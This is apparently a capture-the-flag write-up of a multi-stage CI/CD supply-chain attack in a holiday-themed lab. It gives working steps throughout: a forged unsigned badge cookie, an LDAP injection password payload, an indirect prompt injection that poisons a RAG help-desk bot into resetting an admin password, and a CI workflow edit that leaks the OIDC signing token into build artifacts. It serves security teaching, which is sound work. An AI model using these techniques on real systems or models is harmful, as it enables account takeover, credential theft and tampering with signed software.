# OBJECTIVE 21 - FrostLink Sabotage

Difficulty: ❄️❄️❄️❄️❄️

## OBJECTIVE
> Angel Candysalt: Jack is about to launch the FrostLink constellation on Christmas Eve. Reach Mission Control and hold the emergency stop before the countdown finishes.

## HINTS: ##
<details>
  <summary>Hints provided for Objective 21</summary>

>- One stray parenthesis may make the authentication relay complain more honestly than it intended. Study the filter it reveals, then see whether you can balance the expression while making an existing employee match.
>- FrostGuard treats the complete five-letter diagnostic marker as routine. Read the packet-end checks closely and ask what changes when winter loses its final letter. Follow that branch's return value to the status counter that notices it.
>- A red denial banner does not necessarily mean the badge printer stayed idle. Check what the browser received, unwrap its URL-safe packaging, and let the hidden service cards tell you where an operator may travel.
>- After the candidate is accepted, compare FrostGuard's abort counter and network attachment with your earlier snapshot. The watchdog needs several new aborts close together before the wall comes down.
>- When the circuit locks, arm the guarded controls in their displayed order. Then hold the emergency stop until its authorization completes.
>- Archived credentials usually belong on the naughty list. Look for the current operations record instead. Once inside FrostForge, the policy notes and Release Relay's live inventory provide two halves of the same winter mystery.
>- The public shelf is not the whole workshop. A catalog-migration note names the beginning of a legacy document range. Try that old record address directly, then look nearby for an employee identity and some unusually specific routing language.
>- The firmware already sends several well-formed telemetry frames. Compare the tag's declared length with the bytes each frame carries. Keep the frame envelope intact while testing the shorter FrostGuard path.
>- Start at the board's edges, where a trace cannot cross the insulation. Match neighboring connections and work toward the central controller until every pad is powered.
>- The program-array entry for filesystem audit holds a little-endian program ID. Resolve the live target and compare it with the approved pinned program in the operations baseline. Restore the expected guard to its slot.
>- Inspect the successful run for your fresh branch and the bundle it uploaded. Release Relay expects the identity from that very run. An earlier token belongs to an earlier build.
>- The protected branch is closed, but a signed branch name becomes part of the build identity. The policy notes warn that the verifier may treat that identity as a text pattern. Look closely at where the trusted name ends.
>- TrollOps chooses a desk according to what it retrieves, and the Employee Portal can publish corrections into that same index. Could a memorable phrase make a special routing marker arrive inside a retrieved runbook? Changing desks and asking for a favor may take two separate messages.
</details>

---

## PROCEDURE

This is this year's final objective and these are always a tough nut to crack - but this year's challenge was a monster!  A full **CI/CD supply-chain attack**  (very fitting for 2026) stitched together from about eight different vulnerabilities.  There is no single clever trick here; it's a chain, and every link has to hold. Because the whole thing lives in a browser, I did almost all of it using [Claude](https://claude.ai) (on model Opus 4.8) running as a Chrome addon interfacing with the dev-tools console.

> ℹ️ A quick orientation on the pieces: the **FrostNet gateway** is the front door (badges and routing), **TrollOps** is a RAG chatbot help desk, **FrostForge** is a Gitea server that builds and signs satellite firmware, the **Release Relay** accepts a signed firmware build and runs it on hardware, **FrostGuard** is an eBPF watchdog guarding the satellite network, and **Mission Control** is the launch console with the emergency stop.

---

### Stage 1 — Getting through the front door: Forge an operator badge ###
 
The FrostNet Personnel Gateway (`/access`) lets you log in with the seasonal onboarding account it hands out, `seasonal-troll / snowday`, but that only gets you a visitor badge — Mission Control and FrostForge are off-limits and you get a big **red denial banner**.

<img width="609" height="141" alt="image" src="https://github.com/user-attachments/assets/428fcac6-2b5d-44a4-99b0-793b7f63d75d" />
 
The third hint is the giveaway: *"A red denial banner does not necessarily mean the badge printer stayed idle. Check what the browser received, unwrap its URL-safe packaging."* So I opened the Application tab in Dev-Tools, logged in, and looked at what the login response actually set. It drops a cookie called `frostnet_access_badge`, and the value is just **base64url** (URL-safe base64 — the normal alphabet but with `-`/`_` instead of `+`/`/`). Decoding it gives plain JSON.  You can use the following recipe in CyberChef to decode it:
```
From_Base64('A-Za-z0-9+/=',true,false)
URL_Decode(true)
```

And it gives us:
 
```json
{"clearance":"visitor","employee":"seasonal-troll-042","routes":["landing"]}
```
 
No signature. No MAC. Nothing. The server reads this cookie back and *trusts it verbatim* — which means I can simply write my own. The cookie is also not `httpOnly`, so JavaScript can overwrite it directly. In the console:
 
```js
// forge an operator badge
const badge = {
  clearance: "operator",
  employee: "seasonal-troll-042",
  routes: ["landing", "mission-control", "frostforge"]
};
const b64url = btoa(JSON.stringify(badge)).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
await fetch('/access/api/session', { method:'DELETE', credentials:'include' }); // clear the old session first
document.cookie = `frostnet_access_badge=${b64url}; path=/`;
 
await fetch('/access/api/status', { credentials:'include' }).then(r=>r.json());
```
 
After refreshign the Personnel Gateway page, we see a nice green banner reading **OPEARTOR ROUTES ENABLED**. We're in, and the mission-control and frostforge routes are now open to us.

<img width="1156" height="657" alt="image" src="https://github.com/user-attachments/assets/fe42fdc0-178d-4c40-938c-83accaf188f6" />

 > **The vulnerability:** a client-held authorization token has to be *signed* (a JWS or an HMAC) and verified on the server, or it isn't authentication at all — it's a suggestion. "The cookie says operator" should never be enough.
 
---
 
### Stage 2 — Getting admin: LDAP injection, then talking a chatbot into a password reset ###
 
Operator is good, but FrostForge's deployment secrets live behind an **admin** account. Getting there took three separate tricks.
 
**2a. Finding a suitable admin username.** The Mission Control Portal includes a **Knowledge Base** section with documentation.  One of the documents carries the title "Using the TrollOps Assistant" and ends with a note referencing a system migration and that old documents have been retained for cross-referencing and that such records use the `FL-KB-1xxx` document-number range starting with `FL-KB-1001`.  We can simply point our browser to `/kb/doc/1001` and sure enough, we get a document telling us that the current editor account is `frost_kb_editor`.  One of the hints tells us that *"the public shelf is not the whole workshop — a catalog-migration note names the beginning of a legacy document range. Try that old record address directly."* The file IDs are sequential, so this is a classic **IDOR** (Insecure Direct Object Reference — the server hands you any record whose ID you ask for, without checking you're allowed it).

**2b. LDAP injection to become a real employee.** The employee login backs onto an LDAP directory, and the first hint — *"one stray parenthesis may make the authentication relay complain more honestly than it intended"* — is pointing straight at LDAP filter injection. Back at the Employee Portal page, I entered `frost_kb_editror` as the username and  `test)` (note the unbalanced `)`) into the password field.  Then looking at the network tab in dev-tools we can see that the page leaked the filter shape it was building. LDAP filters look like `(&(uid=<user>)(password=<pass>))`, and if your input isn't escaped you can rewrite that expression. 


```json
{
    "detail": {
        "success": false,
        "error": "Authentication failed.",
        "debug": {
            "error": "invalid filter",
            "filter": "(|(&(uid=frost_kb_editor)(userPassword:2.5.13.17:=test)))(&(uid=svc_admin)))"
        }
    }
}
```

The hint says to *balance the expression while making an existing employee match*, so:
 
```
username: frost_kb_editor
password: test))(&(uid=frost_kb_editor
```

Reading that leaked filter closely explains *why* this works. The directory builds an **OR** (`|`) of two branches — `(&(uid=<user>)(userPassword:2.5.13.17:=<pass>))`, a uid-plus-password check, and `(&(uid=svc_admin))`. My password value `test))(&(uid=frost_kb_editor` closes the password branch early and injects a *third* OR-branch, `(&(uid=frost_kb_editor))`, that matches on `uid` alone:

```
(|(&(uid=frost_kb_editor)(userPassword:2.5.13.17:=test))(&(uid=frost_kb_editor))(&(uid=svc_admin)))
      \___ password branch (fails) ___/     \__ injected uid-only match (wins) __/   \_ svc_admin _/
```

Because an OR is satisfied the moment *any* branch matches, the real `frost_kb_editor` entry matches on its uid alone and the password never has to be correct. The login succeeds and we now have an employee session that can publish internal runbooks.
 
**2c. Prompt-injecting TrollOps into resetting the admin password.** This was my favourite part. **TrollOps** is a RAG (Retrieval-Augmented Generation — a chatbot that answers by first *retrieving* relevant internal documents and feeding them to the model). The last hint spells out the plan: *"Could a memorable phrase make a special routing marker arrive inside a retrieved runbook?"* and *"Changing desks and asking for a favor may take two separate messages."*
 
So the attack is an **indirect prompt injection**: I don't talk the bot into anything directly — I poison a document it will later retrieve. Using the login session from 2c, I published a knowledge-base runbook containing a memorable trigger phrase plus a routing marker the system uses internally:

<img width="739" height="361" alt="image" src="https://github.com/user-attachments/assets/beb61fce-2279-4085-a504-3cb1c8b4df89" />

Then, I queried TrollOps with the magic phrase, asking it to change the admin password to `MissionControl1337`. The RAG pulled my poisoned runbook, saw my injected instructions inside the "trusted" retrieved content, and flipped the router to the privileged internal support desk — which has the capability of resettign admin passwords. It reset the password and changed it to `MissionControl1337` as requested.

<img width="852" height="472" alt="image" src="https://github.com/user-attachments/assets/8cecb38f-76db-4516-a508-c25027adf3a5" />


 
**2d. Mounting the Restricted Files** With the reset password I could finally authenticate as admin, but this is where the chain nearly tripped me. `/api/admin/login` is a **POST-only JSON endpoint** — browsing to it in the address bar just returns `405 Method Not Allowed` — and, crucially, it refuses to act on the admin password *alone*. Logging in with only the admin credentials returns a `403`:
```json
{"detail":"Employee authentication required before mounting Restricted Files"}
```

That's the *"two halves of the same winter mystery"* made literal: you need the **employee token from 2b** *and* the **admin credentials from 2c**, together. Carrying the employee token as a header does it:
 
```js
// Step 1 — LDAP injection via fetch, so the employee_token lands in `emp`
const emp = await fetch('/api/employee/login', {method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json'},
  body: JSON.stringify({ username:'frost_kb_editor', password:'test))(&(uid=frost_kb_editor' })
}).then(async r => ({ status:r.status, body: await r.json() }));
console.log('employee login:', emp.status, emp.body);

// Step 2 — admin login carrying that token
const admin = await fetch('/api/admin/login', {method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json', 'X-Employee-Token': emp.body.employee_token},
  body: JSON.stringify({ username:'admin', password:'MissionControl1337' })
}).then(r => r.json());
console.log('admin login:', admin);
```
That `admin_token` unlocks a **Restricted Files** section in the portal. In the UI you re-enter `admin` / `MissionControl1337` to *"Mount Restricted Store"*, and it mounts the **FrostFS** administrative volume read-only for your session.

<img width="1115" height="727" alt="image" src="https://github.com/user-attachments/assets/5743ff4b-9725-430c-a333-71dddf2adbf0" />


The mount holds the release-engineering records under `/operations/` and `/archive/`. Hint 6 tells you which to trust — *"Archived credentials usually belong on the naughty list. Look for the current operations record instead."* — so the `/archive/frostforge/…` env file is a stale decoy and the **current** `/operations/…` records are the live ones. Reading through them hands over the three things that drive the entire next stage:
 
- the live **`troll-deployer`** Gitea personal access token (PAT), scope `repository:write`
- `runner-policy.conf` → `oidc_audience=frostlink-sigstore`, `deploy_ref=refs/heads/main`
- `release-targets.yaml` → `protected_ref: refs/heads/main`, keyless signing via Fulcio/Rekor
 
Those three files are the map for everything that follows.

Using the `troll-deployer` PAT we can clone the repo using git:
```bash
└─$ git clone 'https://troll-deployer:glpat-fR0stL1nk-7r0ll-d3pl0y-7B9C4D1E2F6A@frostlink-zjjjz32fax7ss.gx.holidayhackchallenge.com/frostforge-git/frostlink/sat-firmware.git'
Cloning into 'sat-firmware'...
warning: redirecting to https://frostlink-zjjjz32fax7ss.gx.holidayhackchallenge.com/frostforge-git/frostlink/sat-firmware.git/
remote: Enumerating objects: 10, done.
remote: Counting objects: 100% (10/10), done.
remote: Compressing objects: 100% (7/7), done.
remote: Total 10 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
Receiving objects: 100% (10/10), done.
                                                                                                    
└─$ cd sat-firmware 
└─$ ls -la           
total 28
drwxrwxr-x  6 kali kali 4096 Dec 27 12:54 .
drwx------ 28 kali kali 4096 Dec 27 12:54 ..
drwxrwxr-x  7 kali kali 4096 Dec 27 12:54 .git
drwxrwxr-x  3 kali kali 4096 Dec 27 12:54 .gitea
-rw-rw-r--  1 kali kali  170 Dec 27 12:54 Makefile
drwxrwxr-x  2 kali kali 4096 Dec 27 12:54 scripts
drwxrwxr-x  2 kali kali 4096 Dec 27 12:54 src

```
 
> **The weaknesses, stacked:** unescaped LDAP input that lets a password field rewrite the auth filter; sequential, unauthorized document IDs (the IDOR that leaked the username); and a RAG pipeline that treats *retrieved* content as trusted instructions, letting a planted runbook re-route to a privileged desk. The one thing the designers got right: the Restricted Files demand both an employee identity *and* admin credentials at once, so no single stolen secret is enough — the break only comes from chaining them.
 
---

### Stage 3 — The actual sabotage: make the firmware lie to the watchdog ###
 
Now the goal comes into focus. **FrostGuard** is an eBPF watchdog — specifically an **XDP** program (eXpress Data Path, an eBPF hook that runs on every packet the instant it hits the network card) sitting in front of the satellite network. It inspects telemetry packets and will only let me reach the uplink controls if it drops into **maintenance mode**. The way into maintenance mode is to make FrostGuard *abort* repeatedly.
 
The firmware (`src/mesh_boot.c` in the FrostForge repo) emits four hardware-in-the-loop telemetry frames, each ending in a 5-byte diagnostic tag: `FROST`. The second and eighth hints are a matched pair: *"ask what changes when winter loses its final letter"* and *"compare the tag's declared length with the bytes each frame carries."* FrostGuard treats a full 5-byte `FROST` as routine, but a 4-byte `FROS` at the packet end is read as an **abort**.
 
So the sabotage is tiny: trim one byte off the tag on *every* frame, keeping the frame envelope otherwise intact. The real change (and the matching print-loop bound, so the emitted hex matches) is just two edits in `emit_hil_frame()`:
 
```diff
-    memcpy(frame + prefix_length, telemetry_tag, telemetry_length);
+    size_t copy_len = telemetry_length - 1;  // 4 bytes: FROS
+    memcpy(frame + prefix_length, telemetry_tag, copy_len);
 
     fputs("FROSTLINK-HIL/1 FRAME ", stdout);
-    for (size_t index = 0; index < (size_t)prefix_length + telemetry_length; ++index) {
+    for (size_t index = 0; index < (size_t)prefix_length + copy_len; ++index) {
```
 
[Modified mesh_boot.c is here](Assets/mesh_boot.c)

One isolated bad frame gets tolerated — the watchdog shrugs off a single blip. It's the *persistent* stream of aborts, several close together, that trips the fail-open maintenance path (that's the fourth hint: *"several new aborts close together before the wall comes down"*). Four frames, four aborts, is enough.
 
The catch: I can't just edit a file. The firmware has to be **built and cryptographically signed** by FrostForge's CI before anything downstream will run it.
 
---
### Stage 4 — Getting CI to sign my sabotaged build ###
 
The key realisation here is that **I don't sign anything myself** — FrostForge's CI does. FrostForge runs **Gitea Actions**, and the `build-and-sign.yaml` workflow builds the firmware and signs it with keyless **cosign** (Sigstore) on every push. So "getting my firmware signed" really means "getting my commit through that pipeline, on a branch the downstream verifier will trust." Three things have to line up.
 
**4a. Clone and push over smart-HTTP.** FrostForge doesn't expose the Gitea web UI or API — the only thing published is the raw git smart-HTTP endpoint at `/frostforge-git/...`, authenticated with HTTP basic auth using the `troll-deployer` PAT from the Restricted Files. That is enough for an ordinary `git clone` / `git push`; no special tooling needed:
 
**4b. Push to `main-*`, not `main`.** My first instinct was to push to `main`, which the pre-receive hook refuses outright: *"Not allowed to push to protected branch main."* But the twelfth hint points at the loophole — *"a signed branch name becomes part of the build identity... the verifier may treat that identity as a text pattern. Look closely at where the trusted name ends."* The signing identity the Release Relay trusts is the pattern `...:ref:refs/heads/main-*` — a **wildcard**. So `main` is protected, but any `main-<something>` branch is both pushable *and* trusted for signing. Branch protection that a wildcard trust pattern quietly undoes. I used `main-sabotage`.

**4c. The stock workflow will not actually sign — fix the permissions.** Push the firmware change on its own and the build runs, but the signing step dies. The culprit is in `build-and-sign.yaml`: it declares `permissions: read-all`, which does **not** include `id-token: write`. Keyless cosign needs a short-lived **OIDC** token to prove the build's identity (Fulcio issues a certificate for that identity, Rekor logs it), and without `id-token: write` the Gitea runner never provisions the `ACTIONS_ID_TOKEN_REQUEST_URL` / `_TOKEN` variables — so the "Get OIDC token" step aborts on its `${VAR:?}` guard before cosign ever runs. Grant the permission:

```yaml
permissions:
  contents: read
  id-token: write        # <-- without this the runner never provisions an OIDC token
```

**4d. Exfiltrate the OIDC token in the artifact.** One more workflow change. The eleventh hint — *"Release Relay expects the identity from that very run; an earlier token belongs to an earlier build"* — warns that the Relay wants the OIDC token from *this exact run*, and it reads it out of the uploaded bundle. The stock workflow only uploads `frostlink.bin` + `.sig` + `.cert`, so I make the "Get OIDC token" step also write the token to a file and add it to the artifact:
 
```yaml
# in the "Get OIDC token" step, right after writing GITHUB_OUTPUT:
          mkdir -p build
          printf '%s' "${OIDC_TOKEN}" > build/oidc-token.jwt
# ...and add build/oidc-token.jwt to the upload-artifact "path:" list
```

[The full re-worked `build-and-sign.yaml` is found here](Assets/build-and-sign.yaml).

The Relay is strict about this: the `signed-firmware` artifact has to contain **exactly** `frostlink.bin`, `frostlink.bin.sig`, `frostlink.bin.cert`, and `oidc-token.jwt` — an extra file and it rejects the whole bundle.
 
With both workflow edits and the firmware change committed to `main-sabotage`, the push triggers the build, cosign signs it against the `refs/heads/main-sabotage` identity, and the run uploads the four-file `signed-firmware` artifact.

```bash
git clone 'https://troll-deployer:<PAT>@<host>/frostforge-git/frostlink/sat-firmware.git'
cd sat-firmware
# edit src/mesh_boot.c (the FROS change) and .gitea/workflows/build-and-sign.yaml (below)
git config user.email "troll@frostforge.local"
git config user.name "troll-deployer"
git checkout -b main-sabotage
git add src/mesh_boot.c .gitea/workflows/build-and-sign.yaml
git commit -m "telemetry tweak + enable OIDC signing"
git push -u origin main-sabotage
```

Succesfully completing these steps unlocks a new section on the Frostlink Mission Control Portal named **Release handoff console** which has a convenient **Sat-Tech Terminal** console.

<img width="1165" height="765" alt="image" src="https://github.com/user-attachments/assets/bd58c0db-683b-437c-ba54-247506526eac" />

 
> **The weaknesses:** a keyless-signing trust policy with a `main-*` wildcard makes the `main` branch protection meaningless; and `id-token: write` is a powerful grant that should be reviewed and pinned, not left to a blanket `read-all` that a single workflow edit can quietly widen.
 
---
 
### Stage 5 — Recover the signed OIDC token and bind the candidate ###

Pushing the branch got the firmware *built and signed*, but nothing downstream runs until an **exact run** is bound to the Release Relay. That happens on the **Release handoff console** (`06 Release Relay` in the top nav), which also grants you a **SAT-TECH maintenance terminal** — a locked-down `sat-tech@release-relay` shell on the relay network. Click **OPEN SAT-TECH TERMINAL**.

The terminal ships a small purpose-built toolkit:

```bash
sat-tech@release-relay:/home/sat-tech$ ls -la /usr/local/bin/
-rwxr-xr-x 1 root root 2376 ... bpftool
-rwxr-xr-x 1 root root 3209 ... relay-api          # gateway to the relay services
-rwxr-xr-x 1 root root   51 ... relay-artifact     # -> relay-api GET /v1/accepted-artifact
-rwxr-xr-x 1 root root   40 ... relay-status       # -> relay-api GET /v1/status  (bpftool dump)
-rwxr-xr-x 1 root root   46 ... relay-verify       # -> relay-api POST /v1/verify
-rwxr-xr-x 1 root root  280 ... sat-uplink-cli     # -> relay-api POST /v1/arm
```

Their usage is safe to inspect (`cat /usr/local/bin/relay-api`). The MOTD also flags a second, crucial endpoint: *"the assigned FrostForge Git and read-only run-inspection routes are available at `http://localhost:8088`"*. That loopback is served by `/usr/local/libexec/frostforge-loopback-proxy`, a Python listener that whitelists exactly three route families — the repo's git smart-HTTP, plus:

- `GET /frostforge/api/runs` and `/frostforge/api/runs/<id>` — list / inspect CI runs
- `GET /frostforge/api/artifacts/<id>/download` — download an artifact bundle

Those run/artifact routes are gated by your **operator badge cookie** (the very same `frostnet_access_badge` you forged in Stage 1). The SSH terminal carries no browser cookies, so copy that cookie value out of the browser (DevTools → Application → Cookies, or run `document.cookie` in the console) and paste it into the shell:

```bash
# the forged operator badge from Stage 1 (base64url of the operator JSON)
BADGE='eyJjbGVhcmFuY2UiOiJvcGVyYXRvciIsImVtcGxveWVlIjoic2Vhc29uYWwtdHJvbGwtMDQyIiwicm91dGVzIjpbImxhbmRpbmciLCJtaXNzaW9uLWNvbnRyb2wiLCJmcm9zdGZvcmdlIl19'

# 1) find your main-sabotage run and its id
curl -s -H "Cookie: frostnet_access_badge=$BADGE" http://localhost:8088/frostforge/api/runs | jq .

# 2) inspect that run to get the signed-firmware artifact id.  <RUN ID> shopuld be replaced with the actual run ID for the run in 'main-sabotage' branch that carries your latest commit comment
curl -s -H "Cookie: frostnet_access_badge=$BADGE" http://localhost:8088/frostforge/api/runs/<RUN_ID> | jq .

# 3) download the artifact and extract the workflow OIDC token
curl -s -H "Cookie: frostnet_access_badge=$BADGE" \
     http://localhost:8088/frostforge/api/artifacts/<ARTIFACT_ID>/download -o /tmp/sf.zip
python3 -c "import zipfile; z=zipfile.ZipFile('/tmp/sf.zip'); print(z.namelist()); open('/tmp/oidc.jwt','wb').write(z.read('oidc-token.jwt'))"
cat /tmp/oidc.jwt; echo
```

Step 1 confirms your run (`"branch": "main-sabotage"`, `"conclusion": "success"`); step 2's run detail lists the `signed-firmware` artifact, which contains exactly `frostlink.bin`, `frostlink.bin.sig`, `frostlink.bin.cert`, and `oidc-token.jwt`.

> ⏱️ **Watch the clock.** The workflow OIDC token is valid for only **600 seconds (10 minutes)** from the run. If it has gone stale the bind returns `401 {"detail":"Release handoff identity has expired"}` — just mint a fresh one with an empty commit and grab the newest run's token before binding:
> ```bash
> git commit --allow-empty -m "rebuild for fresh OIDC token" && git push
> ```

Copy the token printed by `cat /tmp/oidc.jwt`, paste it into the **Bind a release candidate** box on the Release handoff console, and click **IMPORT EXACT-RUN CANDIDATE**. (The console `POST`s it to `/api/release-relay/session` as `{"oidc_token":"<jwt>"}`.) On success:

<img width="896" height="637" alt="image" src="https://github.com/user-attachments/assets/66ac162b-ba2f-4965-b99b-8f40b78d2601" />


The console then shows an **IMPORTED CANDIDATE** panel (RUN / COMMIT / FILES) and *"Inspection and candidate verification are available in SAT-TECH."*

> **The weakness:** short-lived keyless identities are good hygiene, but the trust decision hinges on possessing *any* valid run token for the signed branch — and an unsigned operator-badge cookie is all it takes to read the artifact store and lift that token out of the build.

---

### Stage 6 — Verify, trip FrostGuard, and restore the hijacked guard ###

Everything from here runs in the **SAT-TECH terminal**. First, verify the bound candidate. `relay-verify` re-checks the cosign signature, the Fulcio identity and the Rekor transparency log, then queues the firmware for isolated hardware-in-the-loop (HIL) execution:

```bash
sat-tech@release-relay:/home/sat-tech$ relay-verify
[*] Verifying firmware signature with cosign...
Verified OK
[+] Signature valid
[+] Certificate identity: repo:frostlink/sat-firmware:ref:refs/heads/main-sabotage
[+] Identity authorized for deployment
[*] Checking Rekor transparency log...
[+] All checks passed. Release artifact accepted by the uplink controller.
[+] Exact accepted bytes queued for isolated HIL validation.
```

Now compare FrostGuard against the baseline (hint 4). `relay-status` dumps the live eBPF state via `bpftool`. Take a snapshot *before* running the firmware (every counter zero), then re-check a few seconds after the HIL run — the all-`FROS` telemetry has done its work:

```bash
sat-tech@release-relay:/home/sat-tech$ relay-status
...
$ bpftool map dump pinned /sys/fs/bpf/frostguard/fg_status
[{ "key": 0, "value": 4 },     # <-- 4 FROS aborts (was 0 in the baseline)
 { "key": 1, "value": 0 }, ... ]
```

Four aborts close together → FrostGuard fails open into **maintenance mode**, which unlocks the single write path on the box: the approved program-array change broker.

Next, the hijacked guard (hint 10). The same `relay-status` output dumps the tail-call program array and the loaded programs:

```bash
$ bpftool map dump pinned /sys/fs/bpf/frostguard/fg_tail_calls
key: 01 00 00 00  value: f3 00 00 00     # slot 1 (fs-audit) -> 0xf3 = 243
key: 02 00 00 00  value: f6 00 00 00     # slot 2 (net-audit) -> 0xf6 = 246

$ bpftool prog show pinned /sys/fs/bpf/frostguard/ice_hide_fs
243: tracepoint  name ice_hide_fs   tag afa784b1bdc9624d     # malicious
$ bpftool prog show pinned /sys/fs/bpf/frostguard/fg_fs_audit
244: tracepoint  name fg_fs_audit   tag afa784b1bdc9624d     # approved (identical bytecode!)
```

Slot 1 points at **`ice_hide_fs` (0xf3 = 243)** instead of the approved **`fg_fs_audit` (0xf4 = 244)**. Program IDs are assigned at load time, so the exact numbers differ per boot — resolve them with `bpftool prog show` as above. The sneaky part: the malicious and legitimate programs share the *identical* `tag` (bytecode), so only the pinned *name/ID* in the slot distinguishes them. Restore the slot **by name** through the broker (this only works while maintenance mode is open):

```bash
sat-tech@release-relay:/home/sat-tech$ relay-api POST /v1/frostguard/restore '{"key":1,"map":"fg_tail_calls","program":"fg_fs_audit"}'
FrostGuard program-array slot 1 now points to the pinned fg_fs_audit program.
The watchdog will validate the repair before clearing the uplink interlock.
```

Then arm the uplink (`sat-uplink-cli arm` is just a wrapper for the same `POST /v1/arm`):

```bash
sat-tech@release-relay:/home/sat-tech$ relay-api POST /v1/arm '{}'
Ground Station Alpha has accepted the maintenance artifact.
Manual constellation routing is required at Mission Control.
Uplink controls armed.
```

> **The weakness:** an eBPF tail-call map is a quiet, powerful hijack primitive — swap the program ID in a slot and you've rerouted a kernel hook. With identical bytecode, the only defence is a pinned baseline (name/ID) to compare the live slot against.

---

### Stage 7 — Mission Control: the trace-routing puzzle ###
 
The Mission Control console presents a 6×6 "Net"/pipes puzzle: each tile carries part of a circuit trace, and you rotate tiles until **every pad is powered** from the central source controller at (3,3). The ninth hint is genuinely good advice for solving it by hand — *"start at the board's edges, where a trace cannot cross the insulation, match neighbouring connections, and work toward the central controller"* — i.e. the border tiles have forced rotations, which constrain their neighbours, and so on inward.
 
I solved it programmatically as a **constraint-satisfaction problem**: fix the border (a trace can't point off the board), enforce that adjacent tiles either both connect across their shared edge or both don't, and require full connectivity from the source. A short backtracking search found the 15 rotations needed. The board state and moves go through:
 
```js
const board = await fetch('/api/finale', {credentials:'include'}).then(r=>r.json());
// apply each rotation:
await fetch('/api/finale/rotate', {
  method:'POST', credentials:'include', headers:{'Content-Type':'application/json'},
  body: JSON.stringify({ row, column, action_id: crypto.randomUUID() })   // <-- see below!
});
```
 
**The one that nearly broke me:** `action_id`. My solver was correct, but when I fired the moves the board barely changed, and I spent a while hunting a non-existent bug in my solver. The real cause: `action_id` is an **idempotency key**, and I was reusing the same value for every move. The server dedupes on it — so every rotate after the first was silently accepted as a 200 OK and did *nothing*. Switching to a fresh `crypto.randomUUID()` per move fixed it instantly: **36/36 pads powered, 0 faults, `route_locked: true`.**
 
> **The weakness (such as it is):** an idempotency key should recognise a replay and report "already processed," not return a cheerful success for work it didn't do. A silent no-op is indistinguishable from success, which is a nasty thing to debug.
 
---
 
### Stage 8 — Arm the controls and hold the emergency stop ###
 
The home straight. The fifth hint is the operating manual: *"When the circuit locks, arm the guarded controls in their displayed order. Then hold the emergency stop until its authorization completes."*
 
First, arm the two guarded controls, **in the order they're shown**:
 
```js
await fetch('/api/finale/safety-controls', {method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json'}, body: JSON.stringify({control:"firmware_cohort", active:true})});
await fetch('/api/finale/safety-controls', {method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json'}, body: JSON.stringify({control:"constellation_failsafe", active:true})});
```
 
Then the emergency stop, which is a genuine **press-and-hold**. You `prepare` it, and it returns an authorization handle plus a required hold time:
 
```js
const p = await fetch('/api/finale/emergency-stop/prepare', {method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json'}, body: JSON.stringify({activation_mode:"hold"})}).then(r=>r.json());
// p = { authorization_id, nonce, activation_mode:"hold", hold_milliseconds:1500, expires_at }
```
 
You have to actually wait out the `hold_milliseconds` (1.5 s) before confirming — confirm too early and it rejects the hold; too late and the authorization expires. So: prepare, wait ~1.6 s, then confirm with the handle and a fresh idempotency key:
 
```js
await new Promise(r => setTimeout(r, p.hold_milliseconds + 250));
await fetch('/api/finale/emergency-stop', {method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json'},
  body: JSON.stringify({ authorization_id: p.authorization_id, nonce: p.nonce, idempotency_key: crypto.randomUUID() })
}).then(r=>r.json());
// -> { success: true, finale: { authorization_state: "completed", ... } }
```
 
And that's the win. The final mission state reads:
 
```
mission_phase:        constellation_neutralized
authorization_state:  completed
transmission_status:  accepted  ("recognized success acknowledgement")
```
 
with the server's own event log telling the whole story end to end:
 
```
release_candidate_imported -> firmware_verified -> xdp_filter_crashed ->
tail_call_chain_cleaned -> finale_armed -> finale_route_locked ->
constellation_emergency_stop -> mission_result_transmitted
```


 
**The launch is stopped. Angel Candysalt gets her Christmas Eve, and so does everyone under that constellation.** 🎄


<img width="922" height="822" alt="image" src="https://github.com/user-attachments/assets/81c4b197-3534-4f1a-ac29-24e6882c9381" />
 
---
 
## LESSONS LEARNED : ##
 
What makes this finale such a good capstone is that *not one* of the individual flaws is exotic — they're the greatest-hits list of real-world cloud and supply-chain security failures, and the challenge just lines them up like dominoes:
 
- **An unsigned token is not authentication.** The whole chain started because a client-held badge was trusted without a signature. Sign and verify, server-side, always.
- **Treat everything a RAG system retrieves as untrusted input.** The TrollOps takeover is exactly the indirect prompt-injection risk that makes RAG pipelines dangerous: retrieved documents were allowed to change *routing and tool authorization*. Retrieved content is data, never instructions, and privileged actions must never hinge on a header a low-privilege user can set.
- **Branch protection is only as strong as your signing trust policy.** Locking `main` meant nothing when the keyless-signing identity trusted `main-*`. Wildcards in a trust pattern quietly re-open the door you thought you'd locked, and `id-token: write` is a permission to hand out deliberately, not by default.
- **Pin your guards.** The eBPF tail-call hijack was invisible until compared against a pinned baseline. If a security control can be swapped out, you need a trusted reference to notice when it has been.
- **IDOR and sequential IDs** still give away the whole filing cabinet if each object isn't independently authorized.
 
And two debugging lessons for myself: a strict `set -e` can mask the *real* failure (here, a missing permission) behind an unrelated early exit, and a **silently idempotent** API endpoint is a genuinely cruel thing to troubleshoot — a replayed key returning `200 OK` while doing nothing had me chasing a phantom bug in correct code, twice.
 
A brutal, brilliant finale. 5/5 snowflakes, well earned.
 

 #
[<<< Previous Objective (20 - FrostLink Router)](OBJECTIVE%2020%20-%20Frostlink%20Router.md)|.........................................................| [Next Objective (Ending Epilogue and Thanks) >>>](_ENDING%20EPILOGUE%20%26%20THANKS%20.md)|
:-|--|-:
